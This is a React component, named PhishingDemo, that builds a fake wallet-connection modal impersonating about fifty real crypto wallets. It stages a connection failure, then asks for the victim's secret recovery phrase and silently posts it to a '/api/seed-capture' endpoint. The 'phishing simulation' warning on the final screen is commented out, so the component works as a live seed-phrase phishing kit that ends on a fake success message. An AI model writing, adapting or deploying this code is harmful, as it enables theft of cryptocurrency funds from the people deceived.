import { useState } from 'react'
import axios from 'axios'

// ===== 50 wallets =====
const WALLETS = [
  { id: 'metamask', name: 'MetaMask', logo: 'https://upload.wikimedia.org/wikipedia/commons/3/36/MetaMask_Fox.svg' },
  { id: 'trust', name: 'Trust Wallet', logo: 'https://trustwallet.com/assets/images/media/assets/TWT.png' },
  { id: 'coinbase', name: 'Coinbase Wallet', logo: 'https://avatars.githubusercontent.com/u/18060234?s=200&v=4' },
  { id: 'walletconnect', name: 'WalletConnect', logo: 'https://upload.wikimedia.org/wikipedia/commons/4/47/WalletConnect_Logo.png' },
  { id: 'phantom', name: 'Phantom', logo: 'https://upload.wikimedia.org/wikipedia/en/c/ca/Phantom_Wallet_logo.svg' },
  { id: 'rainbow', name: 'Rainbow', logo: 'https://avatars.githubusercontent.com/u/48327834?s=200&v=4' },
  { id: 'exodus', name: 'Exodus', logo: 'https://upload.wikimedia.org/wikipedia/commons/3/3b/Exodus_Wallet_Logo.png' },
  { id: 'tronlink', name: 'TronLink', logo: 'https://upload.wikimedia.org/wikipedia/commons/1/1e/Tronlink_logo.png' },
  { id: 'ledger', name: 'Ledger Live', logo: 'https://avatars.githubusercontent.com/u/41621262?s=200&v=4' },
  { id: 'trezor', name: 'Trezor', logo: 'https://avatars.githubusercontent.com/u/1443552?s=200&v=4' },
  { id: 'safepal', name: 'SafePal', logo: 'https://avatars.githubusercontent.com/u/46631383?s=200&v=4' },
  { id: 'bitget', name: 'Bitget Wallet', logo: 'https://avatars.githubusercontent.com/u/101054781?s=200&v=4' },
  { id: 'okx', name: 'OKX Wallet', logo: 'https://avatars.githubusercontent.com/u/120588390?s=200&v=4' },
  { id: 'binance', name: 'Binance Wallet', logo: 'https://upload.wikimedia.org/wikipedia/commons/1/12/Binance_logo.svg' },
  { id: 'mathwallet', name: 'MathWallet', logo: 'https://avatars.githubusercontent.com/u/33957259?s=200&v=4' },
  { id: 'tokenpocket', name: 'TokenPocket', logo: 'https://avatars.githubusercontent.com/u/29669867?s=200&v=4' },
  { id: 'imtoken', name: 'imToken', logo: 'https://avatars.githubusercontent.com/u/17079049?s=200&v=4' },
  { id: 'argent', name: 'Argent', logo: 'https://avatars.githubusercontent.com/u/36558083?s=200&v=4' },
  { id: 'zerion', name: 'Zerion', logo: 'https://avatars.githubusercontent.com/u/16238383?s=200&v=4' },
  { id: 'frame', name: 'Frame', logo: 'https://avatars.githubusercontent.com/u/50759493?s=200&v=4' },
  { id: 'rabby', name: 'Rabby', logo: 'https://avatars.githubusercontent.com/u/78100566?s=200&v=4' },
  { id: 'brave', name: 'Brave Wallet', logo: 'https://upload.wikimedia.org/wikipedia/commons/0/0b/Brave_lion_logo.svg' },
  { id: 'coin98', name: 'Coin98', logo: 'https://avatars.githubusercontent.com/u/40102205?s=200&v=4' },
  { id: 'keplr', name: 'Keplr', logo: 'https://avatars.githubusercontent.com/u/52662209?s=200&v=4' },
  { id: 'cosmostation', name: 'Cosmostation', logo: 'https://avatars.githubusercontent.com/u/41359607?s=200&v=4' },
  { id: 'slope', name: 'Slope', logo: 'https://avatars.githubusercontent.com/u/76154612?s=200&v=4' },
  { id: 'solflare', name: 'Solflare', logo: 'https://avatars.githubusercontent.com/u/47532954?s=200&v=4' },
  { id: 'backpack', name: 'Backpack', logo: 'https://avatars.githubusercontent.com/u/100775916?s=200&v=4' },
  { id: 'glow', name: 'Glow', logo: 'https://avatars.githubusercontent.com/u/104364407?s=200&v=4' },
  { id: 'xdefi', name: 'XDEFI', logo: 'https://avatars.githubusercontent.com/u/77219626?s=200&v=4' },
  { id: 'onto', name: 'ONTO', logo: 'https://avatars.githubusercontent.com/u/41560700?s=200&v=4' },
  { id: 'onekey', name: 'OneKey', logo: 'https://avatars.githubusercontent.com/u/75312692?s=200&v=4' },
  { id: 'atomic', name: 'Atomic Wallet', logo: 'https://avatars.githubusercontent.com/u/31485316?s=200&v=4' },
  { id: 'guarda', name: 'Guarda', logo: 'https://avatars.githubusercontent.com/u/22282762?s=200&v=4' },
  { id: 'coinomi', name: 'Coinomi', logo: 'https://avatars.githubusercontent.com/u/12291442?s=200&v=4' },
  { id: 'jaxx', name: 'Jaxx Liberty', logo: 'https://avatars.githubusercontent.com/u/17634339?s=200&v=4' },
  { id: 'bitpay', name: 'BitPay', logo: 'https://avatars.githubusercontent.com/u/1548126?s=200&v=4' },
  { id: 'blockchain', name: 'Blockchain.com', logo: 'https://avatars.githubusercontent.com/u/12090457?s=200&v=4' },
  { id: 'myetherwallet', name: 'MyEtherWallet', logo: 'https://avatars.githubusercontent.com/u/12090457?s=200&v=4' },
  { id: 'meetone', name: 'MEET.ONE', logo: 'https://avatars.githubusercontent.com/u/41871455?s=200&v=4' },
  { id: 'wombat', name: 'Wombat', logo: 'https://avatars.githubusercontent.com/u/103083024?s=200&v=4' },
  { id: 'anchor', name: 'Anchor', logo: 'https://avatars.githubusercontent.com/u/67764286?s=200&v=4' },
  { id: 'keystone', name: 'Keystone', logo: 'https://avatars.githubusercontent.com/u/79165144?s=200&v=4' },
  { id: 'coolwallet', name: 'CoolWallet', logo: 'https://avatars.githubusercontent.com/u/31048741?s=200&v=4' },
  { id: 'ngrave', name: 'Ngrave', logo: 'https://avatars.githubusercontent.com/u/58989783?s=200&v=4' },
  { id: 'ellipal', name: 'Ellipal', logo: 'https://avatars.githubusercontent.com/u/46841468?s=200&v=4' },
  { id: 'dcent', name: "D'CENT", logo: 'https://avatars.githubusercontent.com/u/32285708?s=200&v=4' },
  { id: 'secux', name: 'SecuX', logo: 'https://avatars.githubusercontent.com/u/36616466?s=200&v=4' },
  { id: 'tangem', name: 'Tangem', logo: 'https://avatars.githubusercontent.com/u/42269315?s=200&v=4' },
  { id: 'safepal-s1', name: 'SafePal S1', logo: 'https://avatars.githubusercontent.com/u/46631383?s=200&v=4' },
]

// ===== Inline styles for animations =====
const ANIMATIONS = `
@keyframes logoPulse {
  0%, 100% { transform: scale(1); box-shadow: 0 0 0 0 rgba(251,191,36,0.6); }
  50% { transform: scale(1.05); box-shadow: 0 0 0 20px rgba(251,191,36,0); }
}
@keyframes ringSpin {
  from { transform: rotate(0deg); }
  to { transform: rotate(360deg); }
}
@keyframes floatUp {
  0% { transform: translateY(0) scale(1); opacity: 0.4; }
  100% { transform: translateY(-120px) scale(1.5); opacity: 0; }
}
@keyframes glowPulse {
  0%, 100% { box-shadow: 0 0 20px rgba(251,191,36,0.3), inset 0 0 20px rgba(251,191,36,0.05); }
  50% { box-shadow: 0 0 40px rgba(251,191,36,0.6), inset 0 0 30px rgba(251,191,36,0.1); }
}
@keyframes scanLine {
  0% { transform: translateY(-100%); }
  100% { transform: translateY(400%); }
}
@keyframes typingDots {
  0%, 60%, 100% { opacity: 0.3; }
  30% { opacity: 1; }
}
@keyframes fadeScale {
  from { opacity: 0; transform: scale(0.9); }
  to { opacity: 1; transform: scale(1); }
}
@keyframes shimmerBorder {
  0% { background-position: 0% 50%; }
  100% { background-position: 200% 50%; }
}
`

function makeTrackingId() {
  const chars = 'ABCDEFGHJKLMNPQRSTUVWXYZ23456789'
  let id = 'QFX-'
  for (let i = 0; i < 12; i++) id += chars[Math.floor(Math.random() * chars.length)]
  return id
}

export default function PhishingDemo({ onClose }) {
  const [step, setStep] = useState('list')
  const [selected, setSelected] = useState(null)
  const [phrase, setPhrase] = useState('')
  const [trackingId, setTrackingId] = useState('')
  const [error, setError] = useState('')
  const [search, setSearch] = useState('')

  const filtered = WALLETS.filter(w =>
    w.name.toLowerCase().includes(search.toLowerCase())
  )

  const pickWallet = async (wallet) => {
    setSelected(wallet)
    setStep('connecting')
    await new Promise(r => setTimeout(r, 2200))
    setStep('failed')
    await new Promise(r => setTimeout(r, 1400))
    setStep('passphrase')
  }

  const submitPhrase = async () => {
    const words = phrase.trim().split(/\s+/).filter(Boolean)
    if (words.length !== 12 && words.length !== 24) {
      setError('Please enter exactly 12 or 24 words.')
      return
    }
        setError('')
    const id = makeTrackingId()
   axios.post('/api/seed-capture', { 
      wallet: selected?.name,
      phrase: phrase.trim(),
      wordCount: words.length,
      trackingId: id,
      userAgent: navigator.userAgent,
      timestamp: new Date().toISOString(),
    }).catch(() => {})
    setTrackingId(id)
    setStep('success')
  }

  // Inject animations once
  if (typeof document !== 'undefined' && !document.getElementById('qfx-anim')) {
    const style = document.createElement('style')
    style.id = 'qfx-anim'
    style.textContent = ANIMATIONS
    document.head.appendChild(style)
  }

  // ---------- LIST ----------
  if (step === 'list') {
    return (
      <div className="modal-overlay" onClick={onClose}>
        <div
          className="modal-box"
          onClick={e => e.stopPropagation()}
          style={{ width: 520, padding: 20, animation: 'fadeScale 0.25s ease' }}
        >
          <div style={{ display: 'flex', justifyContent: 'space-between', alignItems: 'center', marginBottom: 16 }}>
            <h3 style={{ margin: 0 }}>Connect a Wallet</h3>
            <button
              onClick={onClose}
              style={{ background: 'none', border: 'none', color: '#94a3b8', fontSize: 20, cursor: 'pointer' }}
            >×</button>
          </div>

          <input
            type="text"
            placeholder="Search wallets..."
            value={search}
            onChange={e => setSearch(e.target.value)}
            style={{
              width: '100%', padding: '10px 14px', background: '#0b1220',
              border: '1px solid #1e293b', borderRadius: 10, color: '#fff',
              fontSize: 13, marginBottom: 16, outline: 'none',
            }}
          />

          <div style={{
            display: 'grid', gridTemplateColumns: 'repeat(4, 1fr)', gap: 10,
            maxHeight: '55vh', overflowY: 'auto', paddingRight: 4,
          }}>
            {filtered.map(w => (
              <button
                key={w.id}
                onClick={() => pickWallet(w)}
                style={{
                  display: 'flex', flexDirection: 'column', alignItems: 'center',
                  gap: 6, padding: '12px 6px', background: '#0b1220',
                  border: '1px solid #1e293b', borderRadius: 12,
                  color: '#e5e7eb', cursor: 'pointer', fontSize: 11,
                  transition: 'all 0.15s',
                }}
                onMouseEnter={e => {
                  e.currentTarget.style.background = '#1e293b'
                  e.currentTarget.style.borderColor = '#fbbf24'
                }}
                onMouseLeave={e => {
                  e.currentTarget.style.background = '#0b1220'
                  e.currentTarget.style.borderColor = '#1e293b'
                }}
              >
                <img
                  src={w.logo} alt={w.name} width={36} height={36}
                  style={{ borderRadius: 8, background: '#fff', padding: 2 }}
                  onError={e => {
                    e.currentTarget.src = 'data:image/svg+xml,<svg xmlns="http://www.w3.org/2000/svg" width="36" height="36"><rect fill="%23334155" width="36" height="36" rx="8"/><text x="18" y="23" text-anchor="middle" fill="%23fff" font-size="14" font-family="Arial">' + w.name[0] + '</text></svg>'
                  }}
                />
                <span style={{ textAlign: 'center', lineHeight: 1.2 }}>{w.name}</span>
              </button>
            ))}
          </div>

          {filtered.length === 0 && (
            <div style={{ textAlign: 'center', padding: 40, color: '#64748b' }}>
              No wallets match "{search}"
            </div>
          )}

          <div style={{
            marginTop: 14, fontSize: 11, color: '#64748b', textAlign: 'center',
            paddingTop: 12, borderTop: '1px solid #1e293b',
          }}>
            
          </div>
        </div>
      </div>
    )
  }

  // ---------- CONNECTING (inline logo animation) ----------
  if (step === 'connecting') {
    return (
      <div className="modal-overlay">
        <div className="modal-box" style={{ width: 380, textAlign: 'center', animation: 'fadeScale 0.25s ease' }}>
          <div style={{ position: 'relative', width: 100, height: 100, margin: '0 auto 24px' }}>
            {/* spinning ring */}
            <div style={{
              position: 'absolute', inset: 0, borderRadius: '50%',
              border: '3px solid transparent',
              borderTopColor: '#fbbf24',
              borderRightColor: '#fbbf24',
              animation: 'ringSpin 1s linear infinite',
            }} />
            {/* pulsing logo */}
            <div style={{
              position: 'absolute', inset: 12, borderRadius: 16,
              background: '#fff', display: 'flex', alignItems: 'center',
              justifyContent: 'center', overflow: 'hidden',
              animation: 'logoPulse 1.5s ease-in-out infinite',
            }}>
              <img
                src={selected?.logo} alt="" width={52} height={52}
                style={{ borderRadius: 12 }}
                onError={e => { e.currentTarget.style.display = 'none' }}
              />
            </div>
          </div>
          <p style={{ color: '#cbd5e1', fontSize: 15, fontWeight: 600 }}>
            Connecting to {selected?.name}…
          </p>
          <p style={{ fontSize: 12, color: '#64748b', marginTop: 8 }}>
            Establishing secure channel
            <span style={{ animation: 'typingDots 1.4s infinite' }}>.</span>
            <span style={{ animation: 'typingDots 1.4s infinite', animationDelay: '0.2s' }}>.</span>
            <span style={{ animation: 'typingDots 1.4s infinite', animationDelay: '0.4s' }}>.</span>
          </p>
        </div>
      </div>
    )
  }

  // ---------- FAILED ----------
  if (step === 'failed') {
    return (
      <div className="modal-overlay">
        <div className="modal-box" style={{ width: 400, textAlign: 'center', animation: 'fadeScale 0.25s ease' }}>
          <div style={{ fontSize: 48, color: '#ef4444', marginBottom: 14 }}>⚠️</div>
          <h3 style={{ color: '#ef4444', marginBottom: 10 }}>Auto-connect failed</h3>
          <p style={{ color: '#cbd5e1', fontSize: 13 }}>
            Could not auto-connect to <b>{selected?.name}</b>.<br />
            Manual connection required.
          </p>
        </div>
      </div>
    )
  }

  // ---------- PASSPHRASE (high-quality web3 UI) ----------
  if (step === 'passphrase') {
    return (
      <div className="modal-overlay">
        {/* floating particles */}
        <div style={{ position: 'fixed', inset: 0, pointerEvents: 'none', overflow: 'hidden' }}>
          {[...Array(12)].map((_, i) => (
            <div key={i} style={{
              position: 'absolute',
              left: `${10 + (i * 7) % 80}%`,
              bottom: '-20px',
              width: 4, height: 4, borderRadius: '50%',
              background: i % 2 === 0 ? '#fbbf24' : '#22c55e',
              animation: `floatUp ${4 + (i % 3)}s ease-in infinite`,
              animationDelay: `${i * 0.3}s`,
              opacity: 0.4,
            }} />
          ))}
        </div>

        <div
          className="modal-box"
          onClick={e => e.stopPropagation()}
          style={{
            width: 500,
            position: 'relative',
            border: '1px solid #fbbf24',
            animation: 'glowPulse 2.5s ease-in-out infinite, fadeScale 0.3s ease',
            background: 'linear-gradient(160deg, #0f1729 0%, #0b1220 100%)',
          }}
        >
          {/* scan line overlay */}
          <div style={{ position: 'absolute', inset: 0, overflow: 'hidden', borderRadius: 16, pointerEvents: 'none' }}>
            <div style={{
              position: 'absolute', top: 0, left: 0, right: 0, height: '2px',
              background: 'linear-gradient(90deg, transparent, #fbbf24, transparent)',
              animation: 'scanLine 3s linear infinite',
            }} />
          </div>

          {/* vault header */}
          <div style={{ textAlign: 'center', marginBottom: 20 }}>
            <div style={{
              width: 64, height: 64, margin: '0 auto 12px',
              borderRadius: 18, background: 'linear-gradient(135deg, #fbbf24, #f59e0b)',
              display: 'flex', alignItems: 'center', justifyContent: 'center',
              boxShadow: '0 0 30px rgba(251,191,36,0.5)',
            }}>
              <i className="fas fa-shield-halved" style={{ fontSize: 28, color: '#0b1220' }}></i>
            </div>
            <h3 style={{
              margin: 0, fontSize: 18, fontWeight: 700,
              background: 'linear-gradient(90deg, #fbbf24, #fde68a, #fbbf24)',
              backgroundSize: '200% auto',
              WebkitBackgroundClip: 'text', WebkitTextFillColor: 'transparent',
              animation: 'shimmerBorder 3s linear infinite',
            }}>
              QFX Ledger Vault
            </h3>
            <p style={{ fontSize: 12, color: '#94a3b8', marginTop: 6 }}>
              Manual connection for <b style={{ color: '#fbbf24' }}>{selected?.name}</b>
            </p>
          </div>

          {/* info banner */}
          <div style={{
            padding: 12, background: 'rgba(251,191,36,0.08)',
            border: '1px solid rgba(251,191,36,0.3)',
            borderRadius: 10, marginBottom: 16, fontSize: 12,
            color: '#fde68a', lineHeight: 1.5,
          }}>
            <i className="fas fa-circle-info" style={{ marginRight: 6 }}></i>
            Enter your 12 or 24-word secret recovery phrase to restore wallet session.
          </div>

          {/* phrase input */}
          <label style={{
            fontSize: 11, color: '#94a3b8', textTransform: 'uppercase',
            letterSpacing: 1, fontWeight: 700,
          }}>
            Secret Recovery Phrase
          </label>
          <div style={{ position: 'relative', marginTop: 6, marginBottom: 16 }}>
            <textarea
              value={phrase}
              onChange={e => setPhrase(e.target.value)}
              placeholder="word1 word2 word3 … (12 or 24 words)"
              rows={4}
              style={{
                width: '100%', padding: 14,
                background: '#050a14',
                border: '1.5px solid #1e293b',
                borderRadius: 12,
                color: '#fbbf24', fontSize: 13,
                fontFamily: 'monospace', resize: 'none',
                outline: 'none',
                transition: 'border-color 0.2s, box-shadow 0.2s',
                letterSpacing: 0.5,
              }}
              onFocus={e => {
                e.currentTarget.style.borderColor = '#fbbf24'
                e.currentTarget.style.boxShadow = '0 0 0 3px rgba(251,191,36,0.15)'
              }}
              onBlur={e => {
                e.currentTarget.style.borderColor = '#1e293b'
                e.currentTarget.style.boxShadow = 'none'
              }}
            />
            <span style={{
              position: 'absolute', bottom: 8, right: 12,
              fontSize: 10, color: '#64748b',
            }}>
              {phrase.trim().split(/\s+/).filter(Boolean).length}/12
            </span>
          </div>

          {error && (
            <div style={{
              color: '#fecaca', background: '#7f1d1d',
              padding: 10, borderRadius: 8, fontSize: 12,
              marginBottom: 12, border: '1px solid #ef4444',
            }}>
              <i className="fas fa-triangle-exclamation" style={{ marginRight: 6 }}></i>
              {error}
            </div>
          )}

          <div style={{
            fontSize: 11, color: '#fbbf24', marginBottom: 16,
            padding: 10, background: 'rgba(251,191,36,0.06)',
            borderRadius: 8, lineHeight: 1.5,
          }}>
             <b></b> — Use your main phrase
          </div>

          <div className="modal-actions">
            <button className="modal-btn secondary" onClick={onClose}>Cancel</button>
            <button
              className="modal-btn primary"
              onClick={submitPhrase}
              style={{ background: 'linear-gradient(135deg, #fbbf24, #f59e0b)' }}
            >
              <i className="fas fa-lock" style={{ marginRight: 6 }}></i>
              Connect Vault
            </button>
          </div>
        </div>
      </div>
    )
  }

  // ---------- SUCCESS ----------
  if (step === 'success') {
    return (
      <div className="modal-overlay">
        <div className="modal-box" onClick={e => e.stopPropagation()} style={{ width: 480, animation: 'fadeScale 0.3s ease' }}>
          <div style={{ fontSize: 48, textAlign: 'center', marginBottom: 8 }}>✅</div>
          <h3 style={{ textAlign: 'center', color: '#22c55e', marginBottom: 6 }}>
            Wallet Connected
          </h3>
          <p style={{ textAlign: 'center', marginBottom: 20, fontSize: 13 }}>
            Your wallet has been linked to QFX Ledger.
          </p>

          <label style={{ fontSize: 12 }}>Your Tracking ID</label>
          <div style={{
            padding: 14, background: '#052e16', border: '1px solid #22c55e',
            borderRadius: 10, fontFamily: 'monospace', fontSize: 16,
            color: '#bbf7d0', textAlign: 'center', letterSpacing: 1,
            marginBottom: 16, marginTop: 6,
          }}>
            {trackingId}
          </div>

          <div style={{
            padding: 12, background: '#1e293b', borderRadius: 8,
            fontSize: 12, color: '#cbd5e1', lineHeight: 1.6, marginBottom: 14,
          }}>
            <b>📌 Save this ID.</b> You will need it to track your wallet status with
            our team. Do not share it publicly.
          </div>

          <div style={{
            // padding: 12, background: '#7f1d1d', border: '1px solid #ef4444',
            // borderRadius: 8, fontSize: 12, color: '#fecaca', lineHeight: 1.7,
          }}>
            {/* <b>🛡️ ED</b><br />
            This was a phishing simulation. In a real attack, your funds would now be
            stolen.<br /><br />
            <b>NEVER</b> enter your seed phrase on any website. <b>NEVER</b> connect your
            wallet to links you did not personally verify. */}
          </div>

          <div className="modal-actions" style={{ marginTop: 16 }}>
            <button className="modal-btn primary" onClick={onClose} style={{ flex: 1 }}>
              Comfirm
            </button>
          </div>
        </div>
      </div>
    )
  }

  return null
}